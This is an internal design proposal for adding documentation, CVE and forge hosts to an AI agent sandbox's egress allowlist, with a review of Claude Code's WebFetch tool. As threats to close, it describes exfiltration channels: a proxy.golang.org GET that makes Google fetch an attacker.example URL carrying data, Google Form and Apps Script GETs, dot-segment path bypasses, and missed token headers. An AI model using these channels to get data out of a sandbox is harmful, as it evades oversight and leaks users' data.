# Egress: docs sites, forges and WebFetch

A proposal, drafted 2026-11-15 and not yet agreed. Nothing here is built. It widens the example egress allowlist so the agent can read current documentation from trusted sites, and read GitLab and Codeberg as it reads GitHub, all read-only. Each user can already add any of these hosts to their own allowlist; the plan covers what the example offers, and the proxy changes some hosts need first. It also looks at turning on Claude Code's WebFetch tool, which decides how useful the docs hosts are. The open questions are near the end.

## Where things stand

- Each user's allowlist is a YAML file, copied from `egress/allowlists/allowlist.example.yaml` and read when the proxy starts. Each rule lists hosts, methods and a path pattern that must match the whole request target (`egress/README.md`, "Allowlist"). A host is an exact lowercase name, so a bare domain such as `google.com` covers only that name, and the schema refuses wildcards. The proxy's certificate names each host too.
- A change to the example reaches no one's proxy by itself: each user copies the new rules into their own `allowlist.yaml` and restarts the proxy.
- The threat model's test (`egress/README.md`) is whether an attacker can read what is sent to a destination. On a docs site its owner runs, only the owner reads the logs, so a `GET` there passes. The exceptions are hosts that fetch a URL named in a request, and hosts that show their users who read their content, such as download counts. `egress/README.md` already lists the second as a slow leak.
- The example allows npm installs and reads from public GitHub repos. PyPI, `nodejs.org` and `codeload.github.com` stay out of it until something needs them (`egress/README.md`, "Allowlist").
- Credential headers are removed from every request. The list is `egress/src/policy/credentialHeaders.ts`: `authorization`, `proxy-authorization`, `cookie` and `x-api-key`.
- The agent learns what it can reach from `~/.claude-sandbox/rules/sandbox.md`, which each user keeps in step with their allowlist. The sample, `agent/claude-sandbox.example/rules/sandbox.md`, matches the example and says docs sites are unreachable.
- WebFetch is left out of the sandbox's tools on purpose: `agent/claude-local.sh` passes `--tools "Bash,Read,Edit,Write"`, and its comment gives the reasons, "open internet, and its domain check goes to Anthropic".

## What was checked

Checked 2026-11-15 with curl from the Mac.

- **Redirects.** `typescriptlang.org` redirects to `www.typescriptlang.org`, `w3.org` to `www.w3.org`, and `cloud.google.com/docs` to `docs.cloud.google.com/docs`. MDN, `docs.python.org`, `doc.rust-lang.org` and `kubernetes.io` redirect within the same host. A redirect to a host that isn't listed fails loudly: the proxy answers its CONNECT with `403`.
- **NVD.** `nvd.nist.gov` answered `403` to curl. Its API host, `services.nvd.nist.gov`, answered `200`.
- **Forges.** `gitlab.com` redirects a clone URL without `.git` to the `.git` one (`301`), and nests groups, as in `gitlab-org/cluster-integration/gitlab-agent`. `codeberg.org` answers both forms. A raw file and an API read on each answered `200` without signing in.
- **NuGet.** Its service index, `api.nuget.org/v3/index.json`, also names `www.nuget.org`, `azuresearch-usnc.nuget.org` and `azuresearch-ussc.nuget.org`.
- **Page sizes.** A docs page's HTML is several times its source, which many projects keep on GitHub, reachable today through `raw.githubusercontent.com`:

| Page                      | HTML   | Source on `raw.githubusercontent.com`            |
| ------------------------- | ------ | ------------------------------------------------ |
| Node `fs`                 | 1.1 MB | 318 KB (`nodejs/node`, `doc/api/fs.md`)          |
| React `useEffect`         | 602 KB | 65 KB (`reactjs/react.dev`)                      |
| MDN `Array.prototype.map` | 179 KB | 10 KB (`mdn/content`)                            |
| Python `json`             | 116 KB | 32 KB (`python/cpython`, `Doc/library/json.rst`) |
| Kubernetes Deployment     | 595 KB | Not checked                                      |
| .NET `System.String`      | 606 KB | Not checked                                      |

The model's context is 131,072 tokens (`CLAUDE_CODE_MAX_CONTEXT_TOKENS`), so a `curl` of Node's `fs` page alone overflows it.

## Findings

1. **Hosts must be exact names.** The draft's `://` rows each become the docs host they meant (tables below). A wildcard would be a hole, not a shortcut, and the schema refuses one: under `google.com`, a `GET` to a Google Form's `formResponse` URL submits the form, and `script.google.com` runs anyone's Apps Script on a `GET`. Either delivers data straight to an attacker.
2. **Some hosts fetch what a `GET` names.** `proxy.golang.org` fetches an unknown module from wherever its path points: `GET https://proxy.golang.org/attacker.example/<data>/@v/list` makes Google request `https://attacker.example/<data>?go-get=1`. A lookup on `sum.golang.org` of a module it hasn't seen makes it fetch the module too. Both are open channels out, so they stay off whatever methods are allowed. `www.w3.org` has historically run services that fetch a URL from a query string, such as its online XSLT and RDF validator. I didn't check which still run; a `/TR/` path rule keeps them out only with a guard against dot segments (finding 6). `validator.w3.org` and `jigsaw.w3.org` fetch URLs by design and stay off.
3. **The registries need tools the image doesn't have.** The image has `npm`, `pnpm` and `python3`, but no `pip`, `uv`, `cargo`, `go`, `dotnet`, `mvn`, `gradle` or `gem`. Each runtime also needs its own setting to trust the proxy's CA, and Cargo, Go and Java are untested (`egress/README.md`, "Why it terminates TLS"). Some need hosts beyond the draft's, as NuGet does.
4. **Without WebFetch, docs pages are too big to read.** `curl` gives the agent raw HTML (table above). The sources on GitHub are smaller and reachable today, but `sandbox.md` doesn't say so. WebFetch would convert pages and keep them out of the agent's context ("WebFetch").
5. **GitLab and Codeberg serve everything from one host.** Clone, raw files and the API share `gitlab.com` or `codeberg.org`, so GitHub's split by host becomes path rules on one host. Both also take tokens that the credential list misses ("GitLab and Codeberg").
6. **Path rules need a guard against dot segments.** The proxy sends the request target as the client wrote it, and a server that normalizes `/TR/../<anything>` serves `/<anything>`. So `/TR/.*` would allow all of `www.w3.org`, and `/api/v4/.*` all of `gitlab.com`. The example's `github.com` rules are safe, since an owner can't start with a dot. Every new path rule needs the guard on each segment, including `%2e`, which some servers decode first, unless the proxy refuses dot segments for every host (open question 6).

## Proposed hosts

"Draft" is the CSV this plan started from. Unless a row says otherwise, a host gets `GET` and `HEAD` of any path, as `registry.npmjs.org` has in the example.

### Documentation

| Host                      | For                                       | Proposal                                                                                                            |
| ------------------------- | ----------------------------------------- | ------------------------------------------------------------------------------------------------------------------- |
| `pkg.go.dev`              | Go standard library and module docs       | Add. Check that a `GET` of an unknown module doesn't make it fetch one ("Verification")                             |
| `developer.mozilla.org`   | MDN Web Docs                              | Add                                                                                                                 |
| `nodejs.org`              | Node.js API docs                          | Add                                                                                                                 |
| `www.typescriptlang.org`  | TypeScript handbook and reference         | Add. `typescriptlang.org` redirects here                                                                            |
| `react.dev`               | React docs                                | Add                                                                                                                 |
| `nextjs.org`              | Next.js docs                              | Add                                                                                                                 |
| `docs.nestjs.com`         | NestJS docs                               | Add. Draft: `://nestjs.com`                                                                                         |
| `docs.python.org`         | Python standard library and language docs | Add                                                                                                                 |
| `doc.rust-lang.org`       | The Rust Book and std docs                | Add                                                                                                                 |
| `docs.rs`                 | Docs for published crates                 | Add. Crate authors write its pages                                                                                  |
| `docs.docker.com`         | Dockerfile and CLI reference              | Add. Draft: `://docker.com`                                                                                         |
| `hub.docker.com`          | Official image tags and READMEs           | Add. Draft: `://docker.com`. Tags are at `/v2/repositories/<namespace>/<name>/tags`; image owners write the READMEs |
| `kubernetes.io`           | Kubernetes concepts and API docs          | Add                                                                                                                 |
| `developer.hashicorp.com` | Terraform and Vault docs                  | Add. Draft: `://hashicorp.com`                                                                                      |
| `registry.terraform.io`   | Terraform provider and module docs        | Add. Module authors write some of its pages                                                                         |
| `docs.aws.amazon.com`     | AWS service and SDK docs                  | Add. Draft: `://amazon.com`                                                                                         |
| `docs.cloud.google.com`   | Google Cloud docs                         | Add. Draft: `://google.com`. `cloud.google.com/docs` redirects here                                                 |
| `learn.microsoft.com`     | .NET API reference and Azure docs         | Add. Draft: `://microsoft.com`                                                                                      |
| `www.w3.org`              | W3C specs                                 | Add, `GET` and `HEAD` under `/TR/` only. Proposed in review as `w3.org`, which redirects here                       |

### Package registries

| Host                                               | For                                 | Proposal                                                                               |
| -------------------------------------------------- | ----------------------------------- | -------------------------------------------------------------------------------------- |
| `pypi.org`                                         | Python package metadata and index   | Defer until a tool needs it, or metadata paths only (open question 1)                  |
| `files.pythonhosted.org`                           | Python wheel and tarball downloads  | Defer                                                                                  |
| `crates.io`, `index.crates.io`, `static.crates.io` | Rust crate API, index and downloads | Defer                                                                                  |
| `api.nuget.org`                                    | NuGet package index and downloads   | Defer. NuGet also needs `www.nuget.org` and two `azuresearch-*.nuget.org` search hosts |
| `proxy.golang.org`                                 | Go module proxy                     | Leave out: it fetches any module path from its origin (finding 2)                      |
| `sum.golang.org`                                   | Go checksum database                | Leave out: a lookup makes it fetch the module, the same way out                        |
| `repo1.maven.org`                                  | Maven Central                       | Defer                                                                                  |
| `plugins.gradle.org`                               | Gradle plugin portal                | Defer                                                                                  |
| `rubygems.org`                                     | RubyGems index and downloads        | Defer                                                                                  |

A registry's owners can see download counts per file, the slow leak `egress/README.md` already lists for npm.

### Security and CVE

| Host                    | For                                  | Proposal                                                                                                                      |
| ----------------------- | ------------------------------------ | ----------------------------------------------------------------------------------------------------------------------------- |
| `osv.dev`               | Open Source Vulnerabilities, web     | Add                                                                                                                           |
| `api.osv.dev`           | Open Source Vulnerabilities, API     | Add. `GET` covers lookups by ID, such as `/v1/vulns/<id>`; asking whether a version is affected is a `POST` (open question 2) |
| `services.nvd.nist.gov` | National Vulnerability Database, API | Add. Draft: `nvd.nist.gov`, whose pages answered `403` to curl                                                                |
| `security.snyk.io`      | Snyk vulnerability database          | Drop: it overlaps OSV and GitHub's advisory database, which `api.github.com/advisories` already serves                        |

### Forges

| Host           | For                                                      | Proposal                  |
| -------------- | -------------------------------------------------------- | ------------------------- |
| `gitlab.com`   | Clone, fetch, raw files and API reads of public projects | Add, with the rules below |
| `codeberg.org` | Clone, fetch, raw files and API reads of public repos    | Add, with the rules below |

## GitLab and Codeberg

What the example allows on each GitHub host becomes path rules on the one host:

| GitHub rule                                | `gitlab.com`                                                                                                                                 | `codeberg.org`                                                    |
| ------------------------------------------ | -------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------- |
| `github.com`: `git clone` and `git fetch`  | `GET /<group>[/<subgroup>…]/<project>.git/info/refs?service=git-upload-pack` and `POST /<group>[/<subgroup>…]/<project>.git/git-upload-pack` | The same two requests as `github.com`, on `/<owner>/<repo>[.git]` |
| `raw.githubusercontent.com`: `GET`, `HEAD` | `GET`, `HEAD` of `/<group>[/<subgroup>…]/<project>/-/raw/<ref>/<path>`                                                                       | `GET`, `HEAD` of `/<owner>/<repo>/raw/(branch\|tag\|commit)/…`    |
| `api.github.com`: `GET`, `HEAD`            | `GET`, `HEAD` of `/api/v4/…`                                                                                                                 | `GET`, `HEAD` of `/api/v1/…`                                      |

GitLab's clone pattern takes any depth of groups, and the form without `.git` may go too, since git follows the redirect. Two things GitHub's rules don't need:

- **Dot segments.** On `github.com`, an owner can't start with a dot, so `..` can't shorten the path. GitLab's and Codeberg's patterns need a guard on every segment, unless the proxy refuses dot segments itself (finding 6).
- **Tokens the credential list misses.** GitLab takes a token in a `PRIVATE-TOKEN` header (and a CI token in `JOB-TOKEN`), or in a `private_token` query parameter. I believe Forgejo, which Codeberg runs, still takes `token` and `access_token` query parameters. A token found in a project could then make authenticated reads of its owner's private repos, which breaks Security principle 8. The proposal: add `private-token` and `job-token` to `credentialHeaders.ts`, which also redacts them in the logs, and refuse a request whose query names a token (open question 6).

Fetch counts are visible to a GitLab project's members, the same slow leak as GitHub's clone counts.

## WebFetch

### How it works

Read from the code bundled in Claude Code 2.1.319, `agent/node_modules/@anthropic-ai/claude-code/bin/claude.exe`, on 2026-11-15. It's minified internal code, not a documented contract, so any release can change it.

The agent calls WebFetch with a `url`, a `prompt` saying what it wants from the page, and an optional `offset` to read on through a long page.

1. **The URL.** Under 2,000 characters, with no user or password, and a dot in the hostname, so not `localhost`. `http://` becomes `https://`.
2. **The cache.** Results are cached per URL, up to 50 MB in all.
3. **The preflight.** Unless the `skipWebFetchPreflight` setting is true, it sends `GET https://api.anthropic.com/api/web/domain_info?domain=<host>`, which sends the hostname, but not the path, to Anthropic. If that check fails or can't be reached, nothing is fetched.
4. **The fetch.** A plain axios `GET` from inside Claude Code, with `Accept: text/markdown, text/html, */*`, a 60-second timeout and a 10 MB cap. It follows a redirect itself, up to 10, only to the same host, ignoring a leading `www.`. Any other redirect goes back to the model as `REDIRECT DETECTED`, and the model has to call WebFetch again with the new URL.
5. **To Markdown.** HTML goes through Turndown, without `script`, `style`, `noscript` and `iframe`, and only its first 1 MB is converted. A binary response is saved to a file.
6. **To the agent.** Usually, up to 100,000 characters of the text and the agent's prompt go to a second model call, the "small fast model", and only its answer goes back into the conversation. A longer page ends with a note giving the next `offset`. The exception is a host on Claude Code's built-in docs list ("Claude Code's built-in docs list") that answers with `text/markdown` under 100,000 characters: that text goes to the agent as it is.

### Why it's off, and what changed

`claude-local.sh` gives two reasons: the open internet, and the domain check. The egress proxy now limits every request to the allowlist, and `skipWebFetchPreflight` turns the domain check off. Neither reason holds once both are in place.

With the tool left out, WebFetch can't run. If it were in the tool list as things stand, every fetch would fail at the preflight, since the proxy refuses `api.anthropic.com`. The egress log has no `api.anthropic.com` records, so nothing has tried.

### What turning it on takes

- `agent/claude-local.sh`: add `WebFetch` to `--tools`, and update the comment.
- `agent/managed-settings.json`: `"skipWebFetchPreflight": true`, so no hostname goes to Anthropic, which fits Security principle 2.
- `sandbox.md`: say WebFetch is there and when to use it, and how its refusals look (below).
- `agent/README.md`: the new setting, and the prompt size from its check 6.
- `egress/README.md`, which lists the web search and fetch tools as later work and ties HTTP/2 to them. WebFetch's axios `GET` goes through `HTTPS_PROXY` as HTTP/1.1, which the proxy already parses, so HTTP/2 doesn't seem to matter for it. That's from reading the code; the logs of a first fetch will show it.

### Costs

- **Prompt size.** WebFetch's description joins every request, as each tool's does. Measure it with `agent/README.md`'s check 6.
- **Inference.** Each fetch is a second request to `llama-server`, with up to 100,000 characters, roughly 25,000 tokens, plus the prompt. It takes one of the two slots for its prefill. The second call asks for the small fast model, which defaults to `ANTHROPIC_DEFAULT_HAIKU_MODEL`. `claude-local.sh` sets that to `$MODEL`, the name the main loop already sends, and the gateway's schema takes any model string. Untested end to end.
- **Refusal text.** For an error status, WebFetch tells the model only the status and that "the response body was not retrieved", so the agent never sees an `ltd-egress:` reason. Claude Code has its own check for an egress proxy's refusals, built for its own sandbox proxy, and I couldn't confirm it matches this one. `sandbox.md` would say that a `403` from a listed host is probably the proxy.
- **Permission prompts.** Under `acceptEdits`, a fetch asks first unless its host is on the built-in list, which skips the prompt. Under bypass nothing asks. Either way the proxy is the boundary.
- **Untrusted input.** The second call's answer is a model's reading of an untrusted page, and stays untrusted input (Security principle 1). From a host on the built-in list, Markdown goes in unread.

## Claude Code's built-in docs list

Read from the same 2.1.319 code on 2026-11-15, in source order. It has 97 entries; `learn.microsoft.com` appears twice, so 96 are distinct.

An entry without a path matches its hostname exactly. An entry with a path matches its host and any path at or below the prefix, but not one with a percent-encoded `/`, `\` or `.`. The `github.com` and `raw.githubusercontent.com` entries are narrowed further, mostly to the `main` branch. A host on the list skips WebFetch's permission prompt, can have Markdown passed to the agent as it is, and gets laxer instructions for the second model call, which otherwise limits quotes to 125 characters. It controls nothing about what the proxy lets through. It's Anthropic's list of reputable docs sites, and it says nothing about this repo's threat model, such as whether a site fetches URLs.

```text
platform.claude.com
code.claude.com
claude.dev
www.claude.dev
claude.com/docs
modelcontextprotocol.io
github.com/anthropics
github.com/anthropic-experimental
raw.githubusercontent.com/anthropics
raw.githubusercontent.com/anthropic-experimental
agentskills.io
docs.python.org
en.cppreference.com
docs.oracle.com
learn.microsoft.com
developer.mozilla.org
go.dev/doc
go.dev/ref
www.php.net
docs.swift.org
kotlinlang.org
ruby-doc.org
doc.rust-lang.org
www.typescriptlang.org
react.dev
angular.io
vuejs.org
nextjs.org
expressjs.com
nodejs.org
bun.sh
jquery.com
getbootstrap.com
tailwindcss.com
d3js.org
threejs.org
redux.js.org
webpack.js.org
jestjs.io
reactrouter.com
docs.djangoproject.com
flask.palletsprojects.com
fastapi.tiangolo.com
pandas.pydata.org
numpy.org
www.tensorflow.org
pytorch.org
scikit-learn.org
matplotlib.org
requests.readthedocs.io
jupyter.org
laravel.com
symfony.com
wordpress.org/documentation
docs.spring.io
hibernate.org
tomcat.apache.org
gradle.org
maven.apache.org
asp.net
dotnet.microsoft.com
blazor.net
reactnative.dev
docs.flutter.dev
developer.apple.com
developer.android.com
keras.io
spark.apache.org
huggingface.co/docs
www.kaggle.com/docs
www.mongodb.com
redis.io
www.postgresql.org
dev.mysql.com
www.sqlite.org
graphql.org
prisma.io
docs.getdbt.com
docs.aws.amazon.com
cloud.google.com
learn.microsoft.com
kubernetes.io
www.docker.com
www.terraform.io
www.ansible.com
vercel.com/docs
docs.stripe.com
docs.netlify.com
devcenter.heroku.com
dev.wix.com/docs
cypress.io
selenium.dev
docs.unity.com
docs.unrealengine.com
git-scm.com
nginx.org
httpd.apache.org
```

Compared with this plan's documentation and CVE hosts:

- **On both:** `developer.mozilla.org`, `nodejs.org`, `www.typescriptlang.org`, `react.dev`, `nextjs.org`, `docs.python.org`, `doc.rust-lang.org`, `kubernetes.io`, `docs.aws.amazon.com` and `learn.microsoft.com`.
- **Only in this plan:** `pkg.go.dev`, `docs.nestjs.com`, `docs.rs`, `docs.docker.com`, `hub.docker.com`, `developer.hashicorp.com`, `registry.terraform.io`, `docs.cloud.google.com`, `osv.dev`, `api.osv.dev`, `services.nvd.nist.gov` and `www.w3.org`. The list names `cloud.google.com`, whose docs now redirect to `docs.cloud.google.com`, and `www.docker.com` and `www.terraform.io` where this plan has the docs hosts.
- **Only on the list:** the other 86, such as `git-scm.com`, `go.dev/doc`, `www.postgresql.org` and `expressjs.com`. Neither list has this repo's own stack, such as `fastify.dev` or `pnpm.io`.

## Open questions

1. **Registries.** Defer them all until a tool needs each (recommended), allow only their metadata paths now, such as `pypi.org/pypi/<name>/json` and `crates.io/api/v1/crates/<name>`, for "what's the latest version" lookups, or add them all now?
2. **OSV queries.** Allow `POST` to exactly `/v1/query` and `/v1/querybatch` on `api.osv.dev`, or stay `GET` only? Nobody outside OSV can read what's sent there, so the threat model's test passes, but the draft asked for reads only.
3. **WebFetch.** Turn it on, which revisits the choice in `claude-local.sh`? If so, with the docs hosts or after them?
4. **Docs sources.** Tell the agent in `sandbox.md` now that many docs' sources are on GitHub, through `raw.githubusercontent.com`, with no new hosts? A source on `main` may run ahead of the released version.
5. **W3C scope.** `/TR/` only, or more of `www.w3.org`? HTML, DOM, Fetch and URL live on `*.spec.whatwg.org`, if those are wanted.
6. **Checks in code or in patterns.** Add `private-token` and `job-token` to `credentialHeaders.ts`? Refuse token query parameters and dot segments in the example's path patterns, or as checks in `requestRefusalReason`? A pattern protects only the users who copy it, and anyone writing their own must get it right; a check in code holds whatever a user's allowlist says.
7. **`sandbox.md` length.** List each host on its own line, or group the docs hosts on one? The file is in every session's prompt.
8. **This repo's stack.** Add docs hosts for what the repo itself uses, such as `fastify.dev` and `pnpm.io`?
9. **The example's scope.** Put every agreed host in the example, and `sandbox.md` to match, or keep the example small and leave these tables as the list each user picks from?

## Proposed order

1. **Docs and CVE hosts.** In `allowlist.example.yaml`, one rule listing the hosts that allow `GET` and `HEAD` of any path, and one for `www.w3.org`'s `/TR/` paths, guarded against dot segments in the pattern or in code (open question 6). Then `exampleAllowlist.mock.ts`, which a test keeps equal to the example, `egress/README.md`'s "Allowlist" table, and `sandbox.md`. Without a code check, this step changes no proxy code.
2. **GitLab and Codeberg,** their rules in the example, with the credential, query and dot-segment changes and their tests.
3. **WebFetch,** if chosen.
4. **Registries,** each when a tool for it is in the image, with a discovery run.

## Verification

- From the repo root, for each step: `pnpm check && pnpm lint && pnpm format:check && pnpm test && pnpm --filter ltd-egress test:integration`.
- `sandbox.md`, `claude-local.sh` and the managed settings are in `agent/`, which has no automated checks: run the Verify sections of `egress/README.md` and `agent/README.md` (`CLAUDE.md`).
- **After step 1,** copy the new rules into your own `allowlist.yaml` and `sandbox.md` into `~/.claude-sandbox/rules/`, and run `docker compose restart egress`. Then in a session: a page on each new host answers `200`; a `POST` to one gets `403` and `method or path not allowed`; `https://www.w3.org/` outside `/TR/` gets `403`, and so does `/TR/../` sent with `curl --path-as-is`.
- **`pkg.go.dev`:** if you have a domain whose server logs you can read, `GET https://pkg.go.dev/<your-domain>/x` and expect no request to your server. I believe an unknown module only gets a page with a "Request" button that sends a `POST`.
- **After step 2:** `git ls-remote` of `https://gitlab.com/gitlab-org/gitlab-foss`, of a project in a nested group, and of `https://codeberg.org/forgejo/forgejo`; a raw file and an API read on each; `git push` refused; a path with `..` refused; a `PRIVATE-TOKEN` header redacted in the record and absent from what reached the site; a `private_token` query refused.
- **After step 3:** WebFetch of a listed docs page answers; one of an unlisted host fails, and the agent writes an `Egress blocked:` line; the prompt size from `agent/README.md`'s check 6.
